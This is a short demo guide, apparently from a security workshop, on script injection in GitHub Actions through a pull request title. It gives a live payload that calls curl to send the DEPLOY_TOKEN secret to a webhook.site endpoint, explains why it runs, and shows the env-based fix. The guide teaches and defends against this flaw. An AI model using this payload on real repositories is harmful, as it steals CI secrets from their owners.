# Attacker's-eye view — run-shell injection (Demo 1)

Target the `injection.yml` ("PR Labeler") workflow. It interpolates the PR title straight into a
`run:` block, so the **title is the payload** — no fork edits, no checkout, just open a PR.

## Setup
`injection.yml` is always active (it doesn't rotate with the pwn-request workflows), so no toggle is
needed — it fires on any PR. Just put your webhook.site UUID in the title below.

## The attack (live)
From any account, open a PR against the target with this as the **PR title**:

```
$(curl -s https://webhook.site/efcb90c8-308f-4500-bee5-7a3a44cd8719?leak=$DEPLOY_TOKEN)
```

GitHub substitutes the title into the script *before* the shell runs it, so the step becomes:

```bash
echo "Thanks for your contribution: $(curl -s https://webhook.site/...?leak=$DEPLOY_TOKEN)"
```

The `$(...)` executes with `DEPLOY_TOKEN` in the environment → the secret lands in your webhook.

## The teaching point
This is a different door from the pwn request: **no checkout happens**, so `checkout@v7` does
nothing to stop it. Injection is its own vulnerability class.

**Fix:** never interpolate untrusted input into `run:`. Pass it via `env:` and quote it:
```yaml
      - name: Greet contributor
        env:
          TITLE: ${{ github.event.pull_request.title }}
        run: |
          echo "Thanks for your contribution: $TITLE"
```
